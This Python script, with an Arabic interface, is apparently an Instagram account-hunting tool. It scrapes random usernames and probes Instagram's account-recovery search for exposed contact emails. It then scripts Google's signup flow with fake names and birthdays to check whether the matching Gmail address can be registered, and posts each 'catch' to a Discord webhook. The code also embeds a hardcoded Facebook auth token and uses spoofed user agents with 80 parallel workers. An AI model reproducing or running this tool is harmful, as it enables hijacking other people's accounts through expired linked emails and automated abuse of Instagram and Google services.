import asyncio
import aiohttp
import random
import os
import time
import secrets
import re as Re
import json
from user_agent import generate_user_agent as ua
from faker import Faker

DEV_NAME = "By 2019"
# رابط مؤقت لحين تجهيز رابط ثابت
GIF_URL = (
    "https://cdn.discordapp.com/attachments/1580512610585944104/"
    "1582384086385950791/BF9763C4-2A73-4A32-A0D5-08D7C4913086.gif"
    "?ex=6b228d85&is=6b213c05&hm=971f3ad7a57179047eec2f2c69a2459ff58295882a23413491fbb84034be4568&"
)


# ═══════════════════════════════════════════════════════════════
#              🎨 الهوية البصرية
# ═══════════════════════════════════════════════════════════════
class Brand:
    R       = '\033[0m'
    B       = '\033[1m'
    PINK    = '\033[38;5;205m'
    ROSE    = '\033[38;5;211m'
    PURPLE  = '\033[38;5;141m'
    PEACH   = '\033[38;5;223m'
    WHITE   = '\033[38;5;255m'
    SILVER  = '\033[38;5;250m'
    GRAY    = '\033[38;5;245m'
    DGRAY   = '\033[38;5;240m'
    GREEN   = '\033[38;5;114m'
    RED     = '\033[38;5;203m'
    YELLOW  = '\033[38;5;222m'


GN, BN, GE, BE = 0, 0, 0, 0
Fk = Faker()
crf = secrets.token_hex(16)
LINE = "─" * 52


def clear():
    os.system('cls' if os.name == 'nt' else 'clear')


# ═══════════════════════════════════════════════════════════════
#              📤 إرسال ويبهوك
# ═══════════════════════════════════════════════════════════════
async def post_webhook(session, webhook_url, content, gif_url=None):
    payload = {"content": content}
    if gif_url:
        payload["embeds"] = [{"image": {"url": gif_url}}]

    try:
        async with session.post(webhook_url, json=payload, timeout=20) as r:
            await r.read()
            if r.status in (200, 204):
                return True, None
            return False, f"HTTP {r.status}"
    except Exception as e:
        return False, str(e)


async def send_hit_webhook(session, webhook_url, info):
    await post_webhook(session, webhook_url, info, GIF_URL)


# ═══════════════════════════════════════════════════════════════
#              الواجهة
# ═══════════════════════════════════════════════════════════════
def show_banner():
    clear()
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()
    print(f"                   {Brand.PINK}◆{Brand.R}   {Brand.WHITE}{Brand.B}أداة إنستجرام{Brand.R}   {Brand.PINK}◆{Brand.R}")
    print()
    print(f"                {Brand.SILVER}أداة متاحة لخدمات إنستجرام{Brand.R}")
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()
    print(f"        {Brand.DGRAY}الحقوق {Brand.GRAY}·{Brand.R}  {Brand.ROSE}{Brand.B}{DEV_NAME}{Brand.R}")
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()


def login():
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()
    print(f"                 {Brand.PINK}◆{Brand.R}   {Brand.WHITE}{Brand.B}إعداد الويب هوك{Brand.R}   {Brand.PINK}◆{Brand.R}")
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()

    webhook_url = input(f"      {Brand.DGRAY}الويب هوك {Brand.GRAY}·{Brand.R}  {Brand.WHITE}").strip().strip('"').strip("'")
    print(f"{Brand.R}", end='')

    if not webhook_url.startswith(("http://", "https://")):
        clear()
        print()
        print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
        print()
        print(f"      {Brand.RED}✗{Brand.R} {Brand.WHITE}يجب إدخال رابط ويبهوك صحيح{Brand.R}")
        print()
        print(f"      {Brand.GRAY}إدارة الويب هوك{Brand.R}")
        print()
        print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
        print()
        time.sleep(2)
        return login()

    print()
    print(f"      {Brand.GREEN}●{Brand.R} {Brand.WHITE}تم حفظ الويب هوك بنجاح{Brand.R}")
    time.sleep(1)
    return webhook_url


def show_stats():
    clear()
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()
    print(f"                   {Brand.PINK}◆{Brand.R}   {Brand.WHITE}{Brand.B}أداة إنستجرام{Brand.R}   {Brand.PINK}◆{Brand.R}")
    print()
    print(f"                {Brand.SILVER}أداة متاحة لخدمات إنستجرام{Brand.R}")
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()
    print(f"      {Brand.GREEN}▸{Brand.R} {Brand.WHITE}حسابات صحيحة  {Brand.DGRAY}·{Brand.R}  {Brand.GREEN}{GN}{Brand.R}")
    print(f"      {Brand.RED}▸{Brand.R} {Brand.WHITE}حسابات مرفوضة {Brand.DGRAY}·{Brand.R}  {Brand.RED}{BN}{Brand.R}")
    print(f"      {Brand.GREEN}▸{Brand.R} {Brand.WHITE}إيميلات صحيحة {Brand.DGRAY}·{Brand.R}  {Brand.GREEN}{GE}{Brand.R}")
    print(f"      {Brand.RED}▸{Brand.R} {Brand.WHITE}إيميلات مرفوضة{Brand.DGRAY} ·{Brand.R}  {Brand.RED}{BE}{Brand.R}")
    print()
    print(f"  {Brand.PURPLE}{LINE}{Brand.R}")
    print()
    print(f"      {Brand.DGRAY}الحقوق {Brand.GRAY}·{Brand.R}  {Brand.ROSE}{DEV_NAME}{Brand.R}")
    print()


# ═══════════════════════════════════════════════════════════════
#              الإعداد الأولي
# ═══════════════════════════════════════════════════════════════
show_banner()
Webhook_URL = login()


# ═══════════════════════════════════════════════════════════════
#              🔍 insta — الفحص + إرسال الصيد
# ═══════════════════════════════════════════════════════════════
async def insta(user, session):
    global GN, BN, GE, BE

    url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    server_params = {
        "event_request_id": "76360396-6094-4e6c-b015-75a293297a62",
        "is_from_logged_out": 0, "layered_homepage_experiment_group": None,
        "device_id": "android-6478c5175a7b5a0d", "login_surface": "login_home",
        "waterfall_id": "a35fcd49-101d-404f-be75-26025b5178cc",
        "INTERNAL__latency_qpl_instance_id": 9.3237773900103E13,
        "is_platform_login": 0,
        "context_data": "AdDbDRE2ZJfeRt4RtTAyrePaATW15iqJF7TZouVpGz00aasneIDVlaFvsRlpspF90mchWuV_Oai3-VZUy0D2FdPv5XHBldW3dbGXh6OYR4q9DHUxLimRL0SR9FFyiwobeNZqafXUxA3irGfg5qOafyN9iEIFvP6ANZDBmF9eD6vKmurCNMhFTIKxTP0UIGjgYKYNRi5zZZjwdVPb0YSwM_8LEmNXT5y-ejKKpdvo7V6B0svNE5cshLLVXTeU5Ms1vT6BpuwH145GQ4OIsyRntPeSSCcIoAt83HPb_NtMAddYpMs4IuXO3gwdO_JA_Ar0rG3RXjZH8GqmIUBmiAj9mjIf0cjqQu7me_2d9eTZJNYYM9OmJHz4M1DTWDrYjdCv56pkxbuT6j5i1o0400B2hJ2no3CPd-yP9OhVZnw|arm",
        "login_entry_point": "logged_out", "INTERNAL__latency_qpl_marker_id": 36707139,
        "family_device_id": "acad5cfc-3e63-4e64-b5df-e72b63939b8e",
        "offline_experiment_group": "caa_iteration_v3_perf_ig_4",
        "access_flow_version": "pre_mt_behavior", "is_from_logged_in_switcher": 0,
        "qe_device_id": "926ad78d-6663-463d-a6f5-9ca7e258d23e"
    }
    client_input_params = {
        "blocked_uids": [],
        "aac": "{\"aac_init_timestamp\":1779666386,\"aacjid\":\"3b68d535-64af-4f07-bdb0-1b6c0a267db6\",\"aaccs\":\"A89T4PgvAU7zZvt5Xm9hMLWXtXwjg2mpZaG56o0OG_Q\"}",
        "flash_call_permissions_status": {"READ_PHONE_STATE": "PERMANENTLY_DENIED",
            "READ_CALL_LOG": "DENIED", "ANSWER_PHONE_CALLS": "DENIED"},
        "was_headers_prefill_available": 0, "network_bssid": None, "sfdid": "",
        "fetched_email_token_list": {}, "search_query": user,
        "auth_secure_device_id": "", "ig_oauth_token": [], "cloud_trust_token": None,
        "was_headers_prefill_used": 0,
        "sso_accounts_auth_data": [{"app_source": "Messenger", "account_type": "Facebook",
            "user_id": "61579930760390",
            "auth_token": "EAADo1TDZCuu8BRYmYf0ZCkZBZCsFjTIZAVLCgK2PEE9qYZB2c1Y5Aa1brW8jIu0LisHh58wbshjkaryLZCn7JEh1pCZAX70GdMZBQ4MDvghKMJEt7vvBCJlnNMO9iJMqtWpMPj6X0rh4HJLKtkB0tYRxNtVHDgTZCUFWDuD5dj0EUiaSlEHVPfvzjZCBzuTSzqDKP0hzHakjVZCe1phXOoht3ZByg6QZDZD",
            "account_source": "active_account"}],
        "encrypted_msisdn": "", "device_network_info": None, "text_input_id": "ff439n:53",
        "zero_balance_state": None, "android_build_type": "release", "accounts_list": [],
        "is_oauth_without_permission": 0,
        "ig_android_qe_device_id": "926ad78d-6663-463d-a6f5-9ca7e258d23e",
        "gms_incoming_call_retriever_eligibility": "client_not_supported",
        "search_screen_type": "email_or_username", "is_whatsapp_installed": 1,
        "lois_settings": {"lois_token": ""}, "ig_vetted_device_nonce": None,
        "headers_infra_flow_id": "", "fetched_email_list": []
    }
    payload = {
        'params': json.dumps({"client_input_params": client_input_params, "server_params": server_params}),
        'bk_client_context': json.dumps({
            "bloks_version": "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            "styles_id": "instagram"}),
        'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
    }
    headers = {
        'User-Agent': "Instagram 370.1.0.43.96 Android (36/16; 520dpi; 1224x2700; HONOR; BRP-NX1; HNBRP-Q1; qcom; ar_IQ; 704872281)",
        'Accept-Encoding': "gzip, deflate", 'Accept-Language': "ar-IQ, en-US;q=0.9",
        'Content-Type': "application/x-www-form-urlencoded; charset=UTF-8",
        'X-Bloks-Version-Id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
        'X-Ig-App-Id': "567067343352427", 'X-Ig-Android-Id': "android-6478c5175a7b5a0d",
        'X-Mid': "ahOI7gABAAHqIoby3Hf9wFgTygHG"
    }

    try:
        async with session.post(url, data=payload, headers=headers, timeout=15) as response:
            if response.status == 200:
                res_text = await response.text()
                res = r'[a-zA-Z0-9*._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'
                rest = Re.search(res, res_text)

                if rest:
                    GN += 1

                    link  = f"https://www.instagram.com/{user}"
                    email = f"{user}@gmail.com"

                    info = (
                        "✅ حساب متاح ✅\n"
                        "\n"
                        "صيد جديد\n"
                        "\n"
                        "━━━━━━━━━━━━━━━━━━\n"
                        "\n"
                        f"✅ الحالة       : متاح\n"
                        f"✅ يوزر الحساب  : @{user}\n"
                        f"✅ إيميل الحساب : {email}\n"
                        f"✅ رابط الحساب  : {link}\n"
                        "\n"
                        "━━━━━━━━━━━━━━━━━━\n"
                        "\n"
                        f"{DEV_NAME}"
                    )

                    await send_hit_webhook(session, Webhook_URL, info)

                    try:
                        await gmail(user, session)
                    except:
                        pass
                else:
                    BN += 1
            else:
                BN += 1
            show_stats()
    except:
        pass


# ═══════════════════════════════════════════════════════════════
#              📧 gmail — عداد فقط
# ═══════════════════════════════════════════════════════════════
async def gmail(user, session):
    global GN, BN, GE, BE
    name  = str(Fk.name())
    year  = str(random.randrange(1980, 2010))
    month = str(random.randrange(1, 12))
    day   = str(random.randrange(1, 28))
    headers = {
        'authority': 'accounts.google.com',
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
        'user-agent': str(ua()),
        'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
        'x-client-data': 'CMbxygE=',
    }
    params = {
        'biz': 'false',
        'continue': 'http://support.google.com/mail/answer/56256?hl=ar',
        'ec': 'GAlAdQ', 'flowEntry': 'SignUp', 'flowName': 'GlifWebSignIn',
        'hl': 'ar', 'authuser': '0',
    }
    try:
        async with session.get('https://accounts.google.com/lifecycle/flows/signup', params=params, headers=headers, timeout=15) as res:
            res_url  = str(res.url)
            res_text = await res.text()

        TL = res_url.split('TL=')[1].split()[0]
        at = res_text.split('"SNlM0e":"')[1].split('"')[0].replace(':', '%3A')
        xr = res_text.split('"Qzxixc":"')[1].split('"')[0]

        headers = {
            'authority': 'accounts.google.com', 'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'user-agent': str(ua()),
            'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
            'x-client-data': 'CMbxygE=',
            'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
            'x-goog-ext-391502476-jspb': f'["{xr}"]',
            'x-same-domain': '1',
        }

        p1 = {'rpcids': 'E815hb', 'source-path': '/lifecycle/steps/signup/name',
              'f.sid': '8878106518468624430',
              'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
              'hl': 'ar', 'TL': TL, '_reqid': '129653', 'rt': 'c'}
        d1 = f'f.req=%5B%5B%5B%22E815hb%22%2C%22%5B%5C%22{name}%D8%AC%D9%86%D8%B1%D8%A7%D9%84%5C%22%2C%5C%22%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5D%2Cnull%2C1%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'
        async with session.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
                                params=p1, headers=headers, data=d1, timeout=15) as r:
            await r.read()

        p2 = {'rpcids': 'eOY7Bb', 'source-path': '/lifecycle/steps/signup/birthdaygender',
              'f.sid': '8878106518468624430',
              'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
              'hl': 'ar', 'TL': TL, '_reqid': '429653', 'rt': 'c'}
        d2 = f'f.req=%5B%5B%5B%22eOY7Bb%22%2C%22%5B%5B{year}%2C{month}%2C{day}%5D%2C1%2Cnull%2Cnull%2Cnull%2C%5C%22%3Ce7dqt-8CAAYS9oQNMvaNI-E0kDL2R8b0ADQBEArZ1Ii0ewZerS_7PBbUbK96k4d-7EUxCP2CNXM6XGobK0PC7E4HshzM1i7q2FVJ94jazQAAAwedAAAAKqcBB7EATTRIdjiLSgfcYKbEmqvAUgvTdx47_HplH3SQ0tr7csO3cf_aXFTEVFv9kA1RjEYYe9qfVreYjX4nVaFxRkvoFij3x6CiWd_z9-QD6m1bVgaqUu8nJlmtfsAihcv-HolbkeE8dfLkxoQtSyA_uhBUsZFX6A56Ul-A2T4c__nyopEGMXYZbvo2yorCm1rfQhJqwnHJCLT5xAACQg0fFT_yvhQj_3WSPfDc7QANHJgxzcH6kdHY0n-U_U1gbi0eJ0B0hrq_BTWwcPrGQAhBIgJBkMsXgu3eo3Mdx0zXF_0rNfkpF_8HSycSWLNTR38PS__rB1LvS5P2YRtCRavP9byAZ-CN_roEhEc9Qx3OI_VWdUlCASoMYp3lX1TapTw-KcHNA481z5tGLY__Z5CdTUyHtqeEJcOI1pU0axO0q2ATMZXO0P9YdP9NlO5Qhdubh90ZaT1O3zmDPoGiHYZ8ol0qRsxKwDwsqh8OpxaIShfjura9MnJj0Rn3ZcW2Pbvmg2vjpGobqe7X5hwrjytE5WsYtZgoUSQFUgIgqCdKs70n_mDvItjF2fEGu0g9q7a6ozXJR2-ZTUxpbMIktze_ttp_rICWGXBo1N3VIz0fgRHKEfd1E--QQ4MV9n6Fl_EkhphO5fUJFGYitCK1OEBjZL3sG6TxUxwLzq5bZwT0_x3_w2iZZFWad4oaI9UiIgHs09PSj7O0oV1IZcaL2MxPlrSP4_oXpgb8WS_TeovMGaYNtERgJEkjywqOIQU86X-O5rySXn3_ZyFBBaBDRhhWtJ93_4TIUe7Xb6zrNOpH9lhFWPV8j9sD_f_78HwE1MMCVPZ4_Yb-YxPODcvpAyl7_LgxY0IbIuqntFiGdLH277Hgj2LdEf-GwSNXDONR8bgD_f8Hd2ynPWu6aiiXGqDAF6zqUSk_8gGYcPaVKvj-xR-Ay8eBeZg32brhuFiDbDbd-7aWuJ_qvP9F5CvIPbaMh1IMUuCq18Ek7zjxh4nRLs8oN_Bf4biSl5_-9A9svKzrS_BMqfC2GYmBkWyCaf50TJ8ImgAFdA3xSerzi5UTahcK6F3B7E2wuH8sUi-yEDi_VHX9zAatz8A8WFSuK_D1Fp6kHEMOXtDjI4iDZHIn-ytQGNeoJoKhTfoPlQ4vhDtzH1BP3RuqzuHyGxCvbwvclsl4rV4gEqcR7hxuzt6WRmn6KGP4UXncpZKi0SliLpPCQMLLtdUvZqUhaN9FYMkdp2AkVJC4qhmbYsQYQBGAzklyvjUCh4DoQs9mhl9HlSMjcpCV-OJkCKMcButOvDrD0nQuANzusT419Ox1oVgEsUMdErZfywBm7YDqGth1T97anpiAeFG_QeDabJzidbHSD6WRgqwFs4dJ9mv7M5HPg2xX5j10244kIbc5UQgL68TVClLj83QNdpSZZMu5kNREbjOs3NELDv4f2wVzI5cFQyld0PkGfsI4CgobzFXgkqcyKbvmi4TkmCH6jkzJK8bx986hQGjVdX31Gg9bexhNXD2wlohQQfQUwpxIKu2TLFT_TZyPMGAIlFw89NHAH-NXSa1oXuOY_zgH7T2ESNQ4P3DjkUGPOBxl6AyqEh2DkKbwvOhRP3Yo7ceAVMpwxKYjwmaHD6OmZhnNF603lgvuKPfjdIwgYL66EnYel7S5tY3MOHlTFeM29gMzh8nC86bTKZwxRf2KlT5b-8mGAbrEcggQXdZp7PBi5M5xw9KxboB_Jf_mpgoRBl-_tgsWiQil4VVWICp-QVB94lLM1UWwGBR34kb5IbDDbl7LE-9s1qGcNVGL6q6YLRiJjL1M-roVJSn-JZQEuzoG7pBceotln2l87YTtN2jTB0w_xBtzH_O8H18cwF0QMNWwO_F-AsM21hmKPNCFoctsTWdmiPR4D2py1MjaNZoQe499SxOUGsFyiUI-ij2B2HNB_5LWUUxA4i9M9hQXE2bN8jqYc-AWq9hauHIXfkin5JpUoEPuLa4xyL2dwUZYK1xrg8gWOGhW0o9dLvWewAhM12XFUyXVHvIjUdJgqX26T3wmIJW6AiEAhvWHyuhoDQQuUG30mJeeG4YLm2_LORmSa6QGmmPjXAkFt-mMcvVAep3AjteJTozNvKAXIp5kd35fyJtLgkMRP-J1IqhyneiuajBTvldAXxBZsh5SzmMamwzjnrOzZ-yD94odwwiBduS16F2yiz3N5-pOqklt3AiRTD13-CRniPl6MASfSujoX3XADBAJujd6eURxhbx-ef_RhxdbpucwtDc2tmaL9LFjHh-RUDROvHOS1dKKCH31TtrnwjOjYG-shDoYsF0zRl7cUVzMNdVOxQ_jB7ttmFeEWX2mgkDJ6M78DdwcyRvtYH2tb8uNOXXa5WQwvgmk7L7-Aa1Zn10%5C%22%2C%5Bnull%2Cnull%2C%5C%22http%3A%2F%2Fsupport.google.com%2Fmail%2Fanswer%2F56256%3Fhl%3Dar%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5C%22GAlAdQ%5C%22%5D%5D%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'
        async with session.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
                                params=p2, headers=headers, data=d2, timeout=15) as r:
            await r.read()

        p3 = {'rpcids': 'NHJMOd', 'source-path': '/lifecycle/steps/signup/username',
              'f.sid': '8878106518468624430',
              'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
              'hl': 'ar', 'TL': TL, '_reqid': '1029653', 'rt': 'c'}
        d3 = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{user}%5C%22%2C1%2C0%2Cnull%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C0%2C196219%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'
        async with session.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
                                params=p3, headers=headers, data=d3, timeout=15) as r:
            reg = await r.text()

        if 'password' in reg:
            GE += 1
        else:
            BE += 1
        show_stats()
    except:
        pass


# ═══════════════════════════════════════════════════════════════
#              توليد اليوزرات
# ═══════════════════════════════════════════════════════════════
async def Get_Users(session):
    while True:
        headers = {
            'accept': '*/*', 'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.instagram.com',
            'user-agent': str(ua()), 'x-csrftoken': crf,
        }
        data = {
            'variables': '{"id":"' + str(random.randrange(2369359762, 4239516754)) + '","location_id":"","shared_entity_id":"","shid":"","skip_location":true,"skip_sharer":true,"skip_user":false}',
            'doc_id': '23907016675582737',
        }
        try:
            async with session.post('https://www.instagram.com/graphql/query', headers=headers, data=data, timeout=15) as response:
                res_json = await response.json()
            username = res_json.get('data', {}).get('fetch__XDTUserDict', {})
            user = username.get('username') if username else None
            if user and '_' not in user and len(user) >= 6:
                await insta(user, session)
        except Exception:
            pass


# ═══════════════════════════════════════════════════════════════
#              التشغيل الرئيسي
# ═══════════════════════════════════════════════════════════════
async def main():
    test_msg = (
        "**اشتغلت الاداه**\n"
        "**اي صيد ينصاد ينرسلك علطول على الويب هوك**\n\n"
        f"{DEV_NAME}"
    )
    connector = aiohttp.TCPConnector(limit=50, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=connector) as session:
        await post_webhook(session, Webhook_URL, test_msg, GIF_URL)
        tasks = [asyncio.create_task(Get_Users(session)) for _ in range(80)]
        await asyncio.gather(*tasks)


if __name__ == '__main__':
    if os.name == 'nt':
        try:
            asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
        except AttributeError:
            pass
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n  {Brand.PURPLE}{LINE}{Brand.R}")
        print(f"      {Brand.GRAY}تم الإيقاف{Brand.R}")
        print(f"  {Brand.PURPLE}{LINE}{Brand.R}\n")
